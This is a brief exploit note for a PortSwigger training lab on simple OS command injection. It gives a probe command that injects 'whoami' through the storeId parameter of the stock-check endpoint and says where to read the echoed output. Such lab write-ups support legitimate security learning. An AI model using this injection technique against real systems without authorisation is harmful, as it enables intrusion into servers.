# OS command injection, simple case

https://portswigger.net/web-security/os-command-injection/lab-simple

## Exploit

1. `python -m lib.cmdi.probe <lab-url> --path /product/stock --param storeId --base 1 --cmd whoami --body productId=1&storeId=1`
2. Read the command output echoed in the response where the stock count would be.
